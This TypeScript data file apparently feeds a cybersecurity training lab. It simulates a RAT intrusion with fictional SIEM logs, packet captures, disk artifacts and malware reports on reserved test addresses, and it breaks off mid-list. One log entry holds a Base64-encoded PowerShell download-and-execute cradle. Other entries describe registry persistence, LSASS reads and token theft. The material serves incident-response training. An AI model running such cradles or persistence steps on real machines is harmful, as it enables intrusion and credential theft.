/**
 * Incident INC-2026-0419 — "Operation Quiet Ledger"
 * Fictional, RFC-reserved (TEST-NET / .example) training telemetry for a
 * Quasar / DarkComet-style Remote Access Trojan (RAT) intrusion.
 */

export interface KillChainStage {
  id: string;
  phase: string;
  mitre: string;
  timestamp: string;
  redTitle: string;
  redAction: string;
  redTooling: string;
  redSuccess: string;
  blueStatus: 'DETECTED' | 'PARTIAL' | 'BLIND SPOT';
  blueTitle: string;
  blueReality: string;
  telemetryGap: string;
  pivotAction: string;
  linkedModule: 'siem' | 'dfir' | 'graph' | 'deck';
}

export const KILL_CHAIN_STAGES: KillChainStage[] = [
  {
    id: 'kc-1',
    phase: '1. Initial Delivery',
    mitre: 'T1566.001 / T1204.002',
    timestamp: '08:12:04 UTC',
    redTitle: 'Spearphish LNK Dropper Executed',
    redAction: 'Scripted email delivers Q3_Invoice_Reconcile.pdf.lnk to m.patel. Clicking invokes hidden PowerShell download cradle pulling stage.ps1 from 203.0.113.77:8443.',
    redTooling: 'LNK Shortcut + PowerShell -Enc',
    redSuccess: 'Point-in-time execution completes in 1.4 seconds.',
    blueStatus: 'PARTIAL',
    blueTitle: 'Email Gateway Allowed, Proxy Logged Spike',
    blueReality: 'Email gateway missed the double-extension LNK inside a passwordless archive. Endpoint saw powershell.exe exit 0 with an obfuscated Base64 argument buried in 14,000 routine events.',
    telemetryGap: 'Command-line auditing only captured truncated args; PowerShell Script Block Logging (4104) was disabled on FIN-WKS-042.',
    pivotAction: 'Filter SIEM by "System & Security" or "RAM Dump" for powershell.exe and decode Base64 in CyberChef.',
    linkedModule: 'siem',
  },
  {
    id: 'kc-2',
    phase: '2. Staging & Execution',
    mitre: 'T1036.005 / T1055',
    timestamp: '08:14:21 UTC',
    redTitle: 'Masqueraded Quasar/DarkComet Implant Spawned',
    redAction: 'Loader drops update_helper.dll, spawns svch0st_upd.exe (PID 4812) inside AppData\\Roaming\\Microsoft\\Telemetry\\, then deletes the original LNK and DLL to evade disk sweeps.',
    redTooling: 'DarkLedger-RAT (.NET IL) + Process Hollowing',
    redSuccess: 'Implant runs resident with masqueraded svchost name (zero instead of "o").',
    blueStatus: 'PARTIAL',
    blueTitle: 'EDR Scored Low — Analyst Sees Suspicious Path',
    blueReality: 'Unsigned binary avoided known AV signatures due to XOR config packing (entropy 7.42). Only endpoint RAM telemetry and Sysmon ProcessCreate reveal svch0st_upd.exe injected into explorer.exe.',
    telemetryGap: 'File deleted from disk before scheduled nightly AV scan; requires FTK Imager/Autopsy carved recovery.',
    pivotAction: 'Open DFIR Lab → FTK Imager / Autopsy & ANY.RUN Sandbox to inspect recovered dropper and PID 4812 tree.',
    linkedModule: 'dfir',
  },
  {
    id: 'kc-3',
    phase: '3. Persistence',
    mitre: 'T1547.001 / T1053.005',
    timestamp: '08:16:02 UTC',
    redTitle: 'HKCU Run Key + Scheduled Task Installed',
    redAction: 'Writes Run key WinTelemetrySync pointing to svch0st_upd.exe --silent and registers backup task \\Microsoft\\Windows\\EdgeSync\\TelemetryTask.',
    redTooling: 'reg.exe + schtasks.exe',
    redSuccess: 'Survives user logoff and full workstation reboot.',
    blueStatus: 'DETECTED',
    blueTitle: 'Registry Write Event Logged in Sysmon EID 13',
    blueReality: 'Rule alerted on Run key creation, but triage queue ranked it Medium because parent process claimed "Telemetry" naming convention.',
    telemetryGap: 'No automated correlation linking the Run key to the earlier proxy spike and unsigned binary.',
    pivotAction: 'Check System & Security feed for Sysmon Event 13 and record the exact HKCU persistence artifact.',
    linkedModule: 'siem',
  },
  {
    id: 'kc-4',
    phase: '4. Command & Control (C2)',
    mitre: 'T1071.001 / T1027',
    timestamp: '08:18:45 UTC',
    redTitle: 'Encrypted Beacon to Port 4443',
    redAction: 'Implant XOR-decodes (0x5A) its embedded C2 config and opens periodic 45-second keepalive beacons over non-standard TCP/4443 with JSON HELLO handshake.',
    redTooling: 'Quasar-style Reverse TCP/HTTPS Beacon',
    redSuccess: 'Interactive remote shell, keylogger, and file exfil channel established.',
    blueStatus: 'BLIND SPOT',
    blueTitle: 'Firewall Blocked 1 Port, Missed 4443 + Raw App Noise',
    blueReality: 'Perimeter firewall blocked initial outbound TCP/6667 (legacy IRC/DarkComet default), creating a false "Blocked" reassurance while fallback TCP/4443 succeeded. Custom app logger emitted Base64 payloads as messy unstructured text.',
    telemetryGap: 'SSL/TLS inspection bypassed for unrecognized telemetry domain; SIEM could not parse raw unstructured app logs until ETL script runs.',
    pivotAction: 'Toggle "Parse Custom Logs" in SIEM, inspect Wireshark Packet #7, and decode the Base64/Hex/XOR C2 string in CyberChef.',
    linkedModule: 'dfir',
  },
  {
    id: 'kc-5',
    phase: '5. Credential Dump & Cloud Pivot',
    mitre: 'T1003.001 / T1528',
    timestamp: '08:23:19 UTC',
    redTitle: 'LSASS Memory Read + OAuth Token Harvest',
    redAction: 'Queries cached browser cookies and cloud SSO refresh token while probing DC-01 (10.14.22.14) SMB/445 and LDAP/389 for lateral movement.',
    redTooling: 'In-memory token scraper + SMB scanner',
    redSuccess: 'Exposes SaaS read token and internal service account scope.',
    blueStatus: 'BLIND SPOT',
    blueTitle: 'Cloud (*aaS) Audit Lag Masked Exfil Attempt',
    blueReality: 'Cloud SaaS API pulls arrive 14 minutes late and omit client Geo/ASN enrichment. Firewall saw SMB 445 connection attempts to DC-01 flagged only as low-severity noise.',
    telemetryGap: 'Delayed SaaS API ingestion created a 14-minute blind spot between endpoint compromise and token replay.',
    pivotAction: 'Correlate Cloud (*aaS) feed timestamps with RAM dump strings & Exposure Graph attack path.',
    linkedModule: 'graph',
  },
];

export type SiemFeed = 'network' | 'system' | 'custom' | 'cloud' | 'memory';
export type SiemSeverity = 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW' | 'INFO';

export interface SiemLog {
  id: string;
  ts: string;
  feed: SiemFeed;
  severity: SiemSeverity;
  host: string;
  source: string;
  summary: string;
  raw: string;
  highlight?: boolean;
  chefPayload?: string;
  chefHint?: string;
}

export const SIEM_FEED_META: Record<SiemFeed, { label: string; short: string; color: string; desc: string }> = {
  network: {
    label: 'Network & Firewall',
    short: 'NET/FW',
    color: 'var(--cyan)',
    desc: 'Perimeter firewall, DNS resolver & NetFlow outbound beacons',
  },
  system: {
    label: 'System & Security',
    short: 'SYS/EDR',
    color: 'var(--emerald)',
    desc: 'Sysmon process create, registry persistence, PowerShell & auth logs',
  },
  custom: {
    label: 'Unstructured App Logs',
    short: 'RAW APP',
    color: 'var(--amber)',
    desc: 'Messy non-standard raw text logs requiring Python ETL parsing',
  },
  cloud: {
    label: 'Cloud (*aaS) Logs',
    short: 'CLOUD',
    color: 'var(--sky)',
    desc: 'Simulated API pull latency (14 min) & fragmented OAuth/audit events',
  },
  memory: {
    label: 'Endpoint Memory (RAM)',
    short: 'RAM DMP',
    color: '#ff6b8b',
    desc: 'Volatile memory forensics, injected processes & in-memory artifacts',
  },
};

export const SIEM_LOGS: SiemLog[] = [
  // ── Network & Firewall ──
  {
    id: 'NET-101',
    ts: '2026-12-26T08:11:48Z',
    feed: 'network',
    severity: 'INFO',
    host: 'FW-EDGE-01',
    source: 'panos-traffic',
    summary: 'Outbound HTTPS allowed to Microsoft update CDN',
    raw: 'src=10.14.22.105 dst=192.0.2.15 dpt=443 proto=TCP action=ALLOW app=ssl bytes=18422 rule=Allow-Corp-Web',
  },
  {
    id: 'NET-102',
    ts: '2026-12-26T08:12:09Z',
    feed: 'network',
    severity: 'HIGH',
    host: 'FW-EDGE-01',
    source: 'suricata-eve',
    summary: 'Suspicious PowerShell user-agent pulling stage.ps1 from TEST-NET-3 staging host',
    raw: 'src=10.14.22.105 dst=203.0.113.77 dpt=8443 proto=TCP action=ALLOW ua="Mozilla/5.0 (Windows NT; PowerShell/5.1)" uri="/stage.ps1" bytes=49120',
    highlight: true,
  },
  {
    id: 'NET-103',
    ts: '2026-12-26T08:18:12Z',
    feed: 'network',
    severity: 'MEDIUM',
    host: 'FW-EDGE-01',
    source: 'panos-traffic',
    summary: 'BLOCKED legacy RAT fallback port TCP/6667 (created false sense of containment)',
    raw: 'src=10.14.22.105 dst=198.51.100.42 dpt=6667 proto=TCP action=DENY reason=policy-deny rule=Block-Legacy-IRC',
  },
  {
    id: 'NET-104',
    ts: '2026-12-26T08:18:45Z',
    feed: 'network',
    severity: 'CRITICAL',
    host: 'DNS-CORP-01',
    source: 'bind-query',
    summary: 'Rare NX-first dynamic DNS lookup for encoded telemetry relay domain',
    raw: 'client=10.14.22.105 query=sync-edge.cobalt-relay.example qtype=A rcode=NOERROR answer=198.51.100.42 ttl=30',
    highlight: true,
  },
  {
    id: 'NET-105',
    ts: '2026-12-26T08:19:30Z',
    feed: 'network',
    severity: 'CRITICAL',
    host: 'FW-EDGE-01',
    source: 'netflow-v9',
    summary: 'Periodic C2 beacon detected on non-standard TCP/4443 (45s interval, 0.96 regularity)',
    raw: 'src=10.14.22.105 dst=198.51.100.42 dpt=4443 proto=TCP action=ALLOW pkts=184 bytes=38412 duration=270s sni=sync-edge.cobalt-relay.example',
    highlight: true,
  },
  {
    id: 'NET-106',
    ts: '2026-12-26T08:23:19Z',
    feed: 'network',
    severity: 'HIGH',
    host: 'SW-CORE-02',
    source: 'zeek-conn',
    summary: 'Internal SMB/445 & LDAP/389 probe from workstation to Domain Controller DC-01',
    raw: 'src=10.14.22.105 dst=10.14.22.14 dpt=445 service=smb orig_bytes=1842 resp_bytes=912 state=SF note=lateral-enum-candidate',
    highlight: true,
  },
  {
    id: 'NET-107',
    ts: '2026-12-26T08:24:02Z',
    feed: 'network',
    severity: 'LOW',
    host: 'FW-EDGE-01',
    source: 'panos-traffic',
    summary: 'Routine NTP synchronization allowed',
    raw: 'src=10.14.22.105 dst=192.0.2.123 dpt=123 proto=UDP action=ALLOW bytes=192',
  },

  // ── System & Security ──
  {
    id: 'SYS-201',
    ts: '2026-12-26T08:12:04Z',
    feed: 'system',
    severity: 'INFO',
    host: 'FIN-WKS-042',
    source: 'WinEvent:4688',
    summary: 'Explorer opened Q3_Invoice_Reconcile.pdf.lnk from Downloads',
    raw: 'EventID=4688 User=CORP\\m.patel Parent=explorer.exe Image=cmd.exe Cmd="/c start /min powershell -NoP -W Hidden -Enc SQBFAFgAIAAo..."',
  },
  {
    id: 'SYS-202',
    ts: '2026-12-26T08:12:05Z',
    feed: 'system',
    severity: 'CRITICAL',
    host: 'FIN-WKS-042',
    source: 'Sysmon:EID-1',
    summary: 'Obfuscated PowerShell -EncodedCommand launched hidden window',
    raw: 'PID=3904 Parent=cmd.exe User=CORP\\m.patel Cmd="powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADcANwA6ADgANAA0ADMALwBzAHQAYQBnAGUALgBwAHMAMQAnACkA"',
    highlight: true,
    chefPayload: 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADcANwA6ADgANAA0ADMALwBzAHQAYQBnAGUALgBwAHMAMQAnACkA',
    chefHint: 'Base64 (UTF-16LE PowerShell)',
  },
  {
    id: 'SYS-203',
    ts: '2026-12-26T08:14:21Z',
    feed: 'system',
    severity: 'CRITICAL',
    host: 'FIN-WKS-042',
    source: 'Sysmon:EID-1',
    summary: 'Unsigned masqueraded binary svch0st_upd.exe (PID 4812) spawned from user AppData',
    raw: 'PID=4812 Image=C:\\Users\\m.patel\\AppData\\Roaming\\Microsoft\\Telemetry\\svch0st_upd.exe Signed=false Company=None SHA256=6757fdbf08ab90c25bdbe9b85962138fb73a9bb58fa100f5ad52ea428806b503',
    highlight: true,
  },
  {
    id: 'SYS-204',
    ts: '2026-12-26T08:16:02Z',
    feed: 'system',
    severity: 'CRITICAL',
    host: 'FIN-WKS-042',
    source: 'Sysmon:EID-13',
    summary: 'Registry persistence added under HKCU Run key (WinTelemetrySync)',
    raw: 'EventType=SetValue PID=4812 Image=svch0st_upd.exe TargetObject=HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WinTelemetrySync Details="C:\\Users\\m.patel\\AppData\\Roaming\\Microsoft\\Telemetry\\svch0st_upd.exe --silent"',
    highlight: true,
  },
  {
    id: 'SYS-205',
    ts: '2026-12-26T08:16:18Z',
    feed: 'system',
    severity: 'HIGH',
    host: 'FIN-WKS-042',
    source: 'WinEvent:4698',
    summary: 'Secondary persistence scheduled task created: \\Microsoft\\Windows\\EdgeSync\\TelemetryTask',
    raw: 'TaskName=\\Microsoft\\Windows\\EdgeSync\\TelemetryTask Trigger=AtLogon Action="svch0st_upd.exe --silent" Author=CORP\\m.patel',
  },
  {
    id: 'SYS-206',
    ts: '2026-12-26T08:17:04Z',
    feed: 'system',
    severity: 'MEDIUM',
    host: 'FIN-WKS-042',
    source: 'Sysmon:EID-23',
    summary: 'Dropper file deleted from Downloads to evade nightly AV sweep',
    raw: 'PID=4812 TargetFilename=C:\\Users\\m.patel\\Downloads\\Q3_Invoice_Reconcile.pdf.lnk Archived=false',
  },
  {
    id: 'SYS-207',
    ts: '2026-12-26T08:23:11Z',
    feed: 'system',
    severity: 'CRITICAL',
    host: 'FIN-WKS-042',
    source: 'Sysmon:EID-10',
    summary: 'Suspicious cross-process memory read handle requested against lsass.exe',
    raw: 'SourcePID=4812 SourceImage=svch0st_upd.exe TargetImage=C:\\Windows\\System32\\lsass.exe GrantedAccess=0x1010 CallTrace=UNKNOWN+0x4F12',
    highlight: true,
  },

  // ── Unstructured Custom Application Logs (Messy!) ──
  {
    id: 'APP-301',
    ts: '2026-12-26T08:10:02Z',
    feed: 'custom',
    severity: 'INFO',
    host: 'FIN-WKS-042',
    source: 'ledger_agent.log',
    summary: 'Routine garbage collection heartbeat',
    raw: '2026-12-26 08:10:02Z :: [ledger_agent] INFO host=FIN-WKS-042 user=m.patel pid=2210 -> gc_cycle complete heap_mb=142 status=ok',
  },
  {
    id: 'APP-302',
    ts: '2026-12-26T08:15:39Z',
    feed: 'custom',
    severity: 'HIGH',
    host: 'FIN-WKS-042',
    source: 'telemetry_shim.log',
    summary: 'Unusual mutex & payload blob registered in custom app log',
    raw: '2026-12-26 08:15:39Z | [telemetry_shim] WARN host=FIN-WKS-042 pid=4812 -> mutex=Global\\QL_RAT_2026_MUTEX state=locked blob=c3luYy1lZGdlLmNvYmFsdC1yZWxheS5leGFtcGxl',
    highlight: true,
    chefPayload: 'c3luYy1lZGdlLmNvYmFsdC1yZWxheS5leGFtcGxl',
    chefHint: 'Base64 C2 Domain',
  },
  {
    id: 'APP-303',
    ts: '2026-12-26T08:18:46Z',
    feed: 'custom',
    severity: 'CRITICAL',
    host: 'FIN-WKS-042',
    source: 'telemetry_shim.log',
    summary: 'Encoded outbound beacon URL dumped in non-standard debug line',
    raw: '2026-12-26 08:18:46Z :: [net_bridge] ALERT host=FIN-WKS-042 user=m.patel pid=4812 dst=198.51.100.42:4443 -> socket_open b64=aHR0cHM6Ly9zeW5jLWVkZ2UuY29iYWx0LXJlbGF5LmV4YW1wbGU6NDQ0My9hcGkvdjIvYmVhY29u retry=45s',
    highlight: true,
    chefPayload: 'aHR0cHM6Ly9zeW5jLWVkZ2UuY29iYWx0LXJlbGF5LmV4YW1wbGU6NDQ0My9hcGkvdjIvYmVhY29u',
    chefHint: 'Base64 Full Beacon URL',
  },
  {
    id: 'APP-304',
    ts: '2026-12-26T08:21:04Z',
    feed: 'custom',
    severity: 'MEDIUM',
    host: 'FIN-WKS-042',
    source: 'ledger_agent.log',
    summary: 'Retry queue spike while posting diagnostic JSON',
    raw: '2026-12-26 08:21:04Z | [sync_worker] WARN host=FIN-WKS-042 pid=2210 -> cache_flush slow ms=814 queue_depth=19',
  },
  {
    id: 'APP-305',
    ts: '2026-12-26T08:22:55Z',
    feed: 'custom',
    severity: 'HIGH',
    host: 'FIN-WKS-042',
    source: 'telemetry_shim.log',
    summary: 'Hex-encoded C2 config cache written to staging buffer',
    raw: '2026-12-26 08:22:55Z :: [cfg_loader] ERR host=FIN-WKS-042 pid=4812 -> raw_hex=73796e632d656467652e636f62616c742d72656c61792e6578616d706c65 xor_hint=0x5A',
    highlight: true,
    chefPayload: '73 79 6E 63 2D 65 64 67 65 2E 63 6F 62 61 6C 74 2D 72 65 6C 61 79 2E 65 78 61 6D 70 6C 65',
    chefHint: 'Hex-encoded C2 Domain',
  },

  // ── Cloud (*aaS) Logs ──
  {
    id: 'CLD-401',
    ts: '2026-12-26T08:37:12Z',
    feed: 'cloud',
    severity: 'MEDIUM',
    host: 'M365-TENANT',
    source: 'graph-audit-api (LAG +14m)',
    summary: 'Delayed ingest: OAuth refresh token issued to unmanaged client fingerprint',
    raw: 'event_time=08:23:08Z ingest_time=08:37:12Z lag=844s op=ConsentToApplication user=m.patel@corp.example src_ip=198.51.100.42 app="TelemetrySync Helper" geo=UNKNOWN',
    highlight: true,
  },
  {
    id: 'CLD-402',
    ts: '2026-12-26T08:37:15Z',
    feed: 'cloud',
    severity: 'HIGH',
    host: 'M365-TENANT',
    source: 'sharepoint-audit (LAG +14m)',
    summary: 'Bulk download of 42 finance spreadsheets initiated right after token issue',
    raw: 'event_time=08:23:44Z ingest_time=08:37:15Z lag=811s op=FileDownloaded count=42 folder="/Finance/Q4_Board/" src_ip=198.51.100.42',
    highlight: true,
  },
  {
    id: 'CLD-403',
    ts: '2026-12-26T08:38:01Z',
    feed: 'cloud',
    severity: 'LOW',
    host: 'AWS-SSO',
    source: 'cloudtrail (LAG +9m)',
    summary: 'ReadOnly role check by automation service account',
    raw: 'event_time=08:29:00Z ingest_time=08:38:01Z op=AssumeRole actor=ci-backup-bot result=SUCCESS',
  },
  {
    id: 'CLD-404',
    ts: '2026-12-26T08:39:10Z',
    feed: 'cloud',
    severity: 'HIGH',
    host: 'GITHUB-ORG',
    source: 'audit-log-stream',
    summary: 'Personal Access Token read attempted on private infra repository',
    raw: 'event_time=08:24:55Z ingest_time=08:39:10Z op=repo.access actor=m.patel src_ip=198.51.100.42 status=BLOCKED_BY_SSO',
  },

  // ── Endpoint Memory Dump (RAM) ──
  {
    id: 'MEM-501',
    ts: '2026-12-26T08:25:00Z',
    feed: 'memory',
    severity: 'CRITICAL',
    host: 'FIN-WKS-042',
    source: 'volatility3:malfind',
    summary: 'PAGE_EXECUTE_READWRITE unbacked region found inside svch0st_upd.exe (PID 4812)',
    raw: 'PID=4812 Process=svch0st_upd.exe VAD=0x000001A40000 Protection=PAGE_EXECUTE_READWRITE Magic=MZ_IN_RAM Entropy=7.42 Note=QuasarLoader-Reflective-DLL',
    highlight: true,
  },
  {
    id: 'MEM-502',
    ts: '2026-12-26T08:25:03Z',
    feed: 'memory',
    severity: 'CRITICAL',
    host: 'FIN-WKS-042',
    source: 'volatility3:netscan',
    summary: 'Active ESTABLISHED reverse TCP socket held by PID 4812 to 198.51.100.42:4443',
    raw: 'Proto=TCPv4 Local=10.14.22.105:51842 Foreign=198.51.100.42:4443 State=ESTABLISHED PID=4812 Owner=svch0st_upd.exe',
    highlight: true,
  },
  {
    id: 'MEM-503',
    ts: '2026-12-26T08:25:07Z',
    feed: 'memory',
    severity: 'HIGH',
    host: 'FIN-WKS-042',
    source: 'volatility3:strings',
    summary: 'XOR-obfuscated C2 configuration buffer extracted from heap of PID 4812',
    raw: 'HeapAddr=0x000001A428B0 Tag=C2_HOST_XOR_0x5A Bytes="29 23 34 39 77 3F 3E 3D 3F 74 39 35 38 3B 36 2E 77 28 3F 36 3B 23 74 3F 22 3B 37 2A 36 3F"',
    highlight: true,
    chefPayload: '29 23 34 39 77 3F 3E 3D 3F 74 39 35 38 3B 36 2E 77 28 3F 36 3B 23 74 3F 22 3B 37 2A 36 3F',
    chefHint: 'XOR Brute-Force / Key 0x5A',
  },
  {
    id: 'MEM-504',
    ts: '2026-12-26T08:25:12Z',
    feed: 'memory',
    severity: 'HIGH',
    host: 'FIN-WKS-042',
    source: 'volatility3:malfind',
    summary: 'Secondary injected thread discovered inside explorer.exe (PPID spoofed)',
    raw: 'PID=6128 Process=explorer.exe StartAddr=0x00007FF900120040 InjectedBy=4812(svch0st_upd.exe) Capability=Keylogger+ClipboardWatch',
  },
];

export interface PcapPacket {
  no: number;
  time: string;
  src: string;
  dst: string;
  protocol: 'DNS' | 'TCP' | 'TLS' | 'HTTP' | 'RAT' | 'SMB';
  len: number;
  info: string;
  payloadText: string;
  hexPayload?: string;
  layers: Array<{ name: string; detail: string }>;
  suspicious?: boolean;
  chefLabel?: string;
}

export const PCAP_PACKETS: PcapPacket[] = [
  {
    no: 1,
    time: '0.000000',
    src: '10.14.22.105',
    dst: '10.14.22.2',
    protocol: 'DNS',
    len: 86,
    info: 'Standard query A sync-edge.cobalt-relay.example',
    payloadText: 'DNS Query IN A sync-edge.cobalt-relay.example (txid=0x4a21)',
    layers: [
      { name: 'Frame 1', detail: '86 bytes on wire, Ethernet II -> IPv4 -> UDP' },
      { name: 'IPv4', detail: 'Src: 10.14.22.105 (FIN-WKS-042) -> Dst: 10.14.22.2 (DNS-CORP-01)' },
      { name: 'DNS', detail: 'Query: sync-edge.cobalt-relay.example [Type A, Class IN]' },
    ],
    suspicious: true,
  },
  {
    no: 2,
    time: '0.018421',
    src: '10.14.22.2',
    dst: '10.14.22.105',
    protocol: 'DNS',
    len: 102,
    info: 'Standard query response A 198.51.100.42 (TTL 30s)',
    payloadText: 'DNS Answer: sync-edge.cobalt-relay.example -> 198.51.100.42 TTL=30',
    layers: [
      { name: 'IPv4', detail: 'Src: 10.14.22.2 -> Dst: 10.14.22.105' },
      { name: 'DNS Answer', detail: 'Low TTL (30s) consistent with fast-flux / rotating C2 relay.' },
    ],
    suspicious: true,
  },
  {
    no: 3,
    time: '0.041902',
    src: '10.14.22.105',
    dst: '203.0.113.77',
    protocol: 'HTTP',
    len: 248,
    info: 'GET /stage.ps1 HTTP/1.1 [PowerShell/5.1]',
    payloadText: 'GET /stage.ps1 HTTP/1.1\r\nHost: 203.0.113.77:8443\r\nUser-Agent: Mozilla/5.0 (Windows NT; PowerShell/5.1)\r\nConnection: close\r\n\r\n',
    layers: [
      { name: 'TCP', detail: 'Src Port: 51790 -> Dst Port: 8443 [PSH, ACK]' },
      { name: 'HTTP', detail: 'Download cradle fetching Stage-2 loader directly by IP.' },
    ],
    suspicious: true,
  },
  {
    no: 4,
    time: '0.189114',
    src: '10.14.22.105',
    dst: '198.51.100.42',
    protocol: 'TCP',
    len: 66,
    info: '51842 → 4443 [SYN] Seq=0 Win=64240 Len=0',
    payloadText: 'TCP SYN 10.14.22.105:51842 -> 198.51.100.42:4443',
    layers: [
      { name: 'TCP', detail: 'Flags: SYN (0x002) — Non-standard C2 listener port 4443' },
    ],
  },
  {
    no: 5,
    time: '0.214003',
    src: '198.51.100.42',
    dst: '10.14.22.105',
    protocol: 'TCP',
    len: 66,
    info: '4443 → 51842 [SYN, ACK] Seq=0 Ack=1',
    payloadText: 'TCP SYN-ACK 198.51.100.42:4443 -> 10.14.22.105:51842',
    layers: [
      { name: 'TCP', detail: 'Flags: SYN, ACK (0x012) — Remote C2 accepted session' },
    ],
  },
  {
    no: 6,
    time: '0.215120',
    src: '10.14.22.105',
    dst: '198.51.100.42',
    protocol: 'TLS',
    len: 214,
    info: 'Client Hello (Self-Signed SNI: sync-edge.cobalt-relay.example)',
    payloadText: 'TLSv1.3 ClientHello SNI=sync-edge.cobalt-relay.example JA3=a0e9f5d64349fb13191bc781f81f42e1',
    layers: [
      { name: 'TLSv1.3', detail: 'SNI: sync-edge.cobalt-relay.example | JA3 matches Quasar/.NET client' },
    ],
    suspicious: true,
  },
  {
    no: 7,
    time: '0.292884',
    src: '10.14.22.105',
    dst: '198.51.100.42',
    protocol: 'RAT',
    len: 171,
    info: '[DarkLedger-RAT] HELLO Handshake (Decrypted Frame / PID 4812)',
    payloadText: '{"op":"HELLO","id":"FIN-WKS-042","pid":4812,"c2":"sync-edge.cobalt-relay.example","key":"0x5A"}',
    hexPayload: '7B 22 6F 70 22 3A 22 48 45 4C 4C 4F 22 2C 22 69 64 22 3A 22 46 49 4E 2D 57 4B 53 2D 30 34 32 22 2C 22 70 69 64 22 3A 34 38 31 32 2C 22 63 32 22 3A 22 73 79 6E 63 2D 65 64 67 65 2E 63 6F 62 61 6C 74 2D 72 65 6C 61 79 2E 65 78 61 6D 70 6C 65 22 2C 22 6B 65 79 22 3A 22 30 78 35 41 22 7D',
    layers: [
      { name: 'RAT Frame', detail: 'Magic: JSON Beacon | Implant: DarkLedger-RAT (Quasar fork)' },
      { name: 'Host / PID', detail: 'FIN-WKS-042 | PID: 4812 (svch0st_upd.exe)' },
      { name: 'Embedded C2', detail: 'sync-edge.cobalt-relay.example | Config XOR Key: 0x5A' },
    ],
    suspicious: true,
    chefLabel: 'Send Hex Frame to CyberChef',
  },
  {
    no: 8,
    time: '0.331044',
    src: '198.51.100.42',
    dst: '10.14.22.105',
    protocol: 'RAT',
    len: 122,
    info: '[DarkLedger-RAT] TASK: enum_tokens + persist_runkey',
    payloadText: '{"op":"TASK","cmd":"reg_persist","alias":"WinTelemetrySync","b64":"c3luYy1lZGdlLmNvYmFsdC1yZWxheS5leGFtcGxl"}',
    layers: [
      { name: 'C2 Command', detail: 'Requests HKCU Run persistence + credential/OAuth harvest' },
    ],
    suspicious: true,
    chefLabel: 'Send Task Payload to CyberChef',
  },
  {
    no: 9,
    time: '4.112090',
    src: '10.14.22.105',
    dst: '10.14.22.14',
    protocol: 'SMB',
    len: 194,
    info: 'SMB2 Negotiate Protocol Request (Lateral Movement Probe → DC-01)',
    payloadText: 'SMB2 Negotiate Request \\\\10.14.22.14\\IPC$ User=CORP\\m.patel',
    layers: [
      { name: 'SMB2', detail: 'Target: DC-01 (10.14.22.14:445) — Admin share recon probe' },
    ],
    suspicious: true,
  },
  {
    no: 10,
    time: '4.502112',
    src: '10.14.22.105',
    dst: '192.0.2.15',
    protocol: 'TLS',
    len: 144,
    info: 'Application Data (Routine SaaS background traffic — noise baseline)',
    payloadText: 'TLSv1.3 Application Data [encrypted corporate SaaS sync]',
    layers: [
      { name: 'TLSv1.3', detail: 'Verified Microsoft root CA — benign background traffic' },
    ],
  },
];

export const DISK_ARTIFACTS = [
  {
    path: 'C:\\Users\\m.patel\\Downloads\\Q3_Invoice_Reconcile.pdf.lnk',
    status: 'RECOVERED (Deleted / Carved)',
    size: '4.2 KB',
    entropy: '5.12',
    sha256: '8983262b8b397611aff3516fe152c52aebcfd391562c6996422143c75ce6bab9',
    note: 'Carved from $MFT unallocated space by FTK Imager. Target executes hidden PowerShell -EncodedCommand.',
    severity: 'CRITICAL' as const,
  },
  {
    path: 'C:\\Users\\m.patel\\AppData\\Roaming\\Microsoft\\Telemetry\\update_helper.dll',
    status: 'RECOVERED (Unlinked)',
    size: '284 KB',
    entropy: '7.42',
    sha256: '7b5f943214d02969444e219d29a8ef2ee7e445030355b77ec08605594fefa521',
    note: 'Packed reflective loader DLL. High entropy (7.42) indicates XOR/AES encrypted payload section (.rsrc).',
    severity: 'CRITICAL' as const,
  },
  {
    path: 'C:\\Users\\m.patel\\AppData\\Roaming\\Microsoft\\Telemetry\\svch0st_upd.exe',
    status: 'PRESENT (Active PID 4812)',
    size: '412 KB',
    entropy: '6.88',
    sha256: '6757fdbf08ab90c25bdbe9b85962138fb73a9bb58fa100f5ad52ea428806b503',
    note: 'Unsigned .NET binary masquerading as Windows svchost.exe (uses digit "0"). Referenced by HKCU Run key.',
    severity: 'CRITICAL' as const,
  },
  {
    path: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WinTelemetrySync',
    status: 'ACTIVE REGISTRY KEY',
    size: '104 B',
    entropy: '—',
    sha256: 'NTUSER.DAT hive offset 0x0018B420',
    note: 'Primary user-mode persistence launching svch0st_upd.exe --silent on every logon.',
    severity: 'HIGH' as const,
  },
  {
    path: 'C:\\Windows\\Prefetch\\SVCH0ST_UPD.EXE-91AC442E.pf',
    status: 'FORENSIC EVIDENCE',
    size: '18.6 KB',
    entropy: '—',
    sha256: 'Execution Count: 2 | Last Run: 08:14:21 UTC',
    note: 'Confirms binary executed twice directly from user AppData roaming directory.',
    severity: 'MEDIUM' as const,
  },
];

export const VT_REPORTS = [
  {
    indicator: '6757fdbf08ab90c25bdbe9b85962138fb73a9bb58fa100f5ad52ea428806b503',
    type: 'SHA-256 (svch0st_upd.exe)',
    score: '41 / 72',
    ratio: 57,
    family: 'MSIL.QuasarRAT / DarkLedger.Gen',
    verdict: 'MALICIOUS',
    tags: ['rat', 'persistence', 'packed', 'unsigned', 'reverse-tcp'],
    engines: [
      { name: 'Defender ATP', result: 'Trojan:MSIL/Quasar!MTB' },
      { name: 'CrowdStrike', result: 'Malicious (confidence 94%)' },
      { name: 'SentinelOne', result: 'Static AI — Suspicious' },
      { name: 'ESET-NOD32', result: 'MSIL/Agent.DQX trojan' },
      { name: 'ClamAV', result: 'Undetected (custom XOR pack)' },
    ],
  },
  {
    indicator: '198.51.100.42',
    type: 'IPv4 (TEST-NET-2 Sim C2)',
    score: '29 / 91',
    ratio: 32,
    family: 'Simulated Bulletproof Relay ASN-64512',
    verdict: 'MALICIOUS',
    tags: ['c2-server', 'port-4443', 'newly-seen', 'self-signed-tls'],
    engines: [
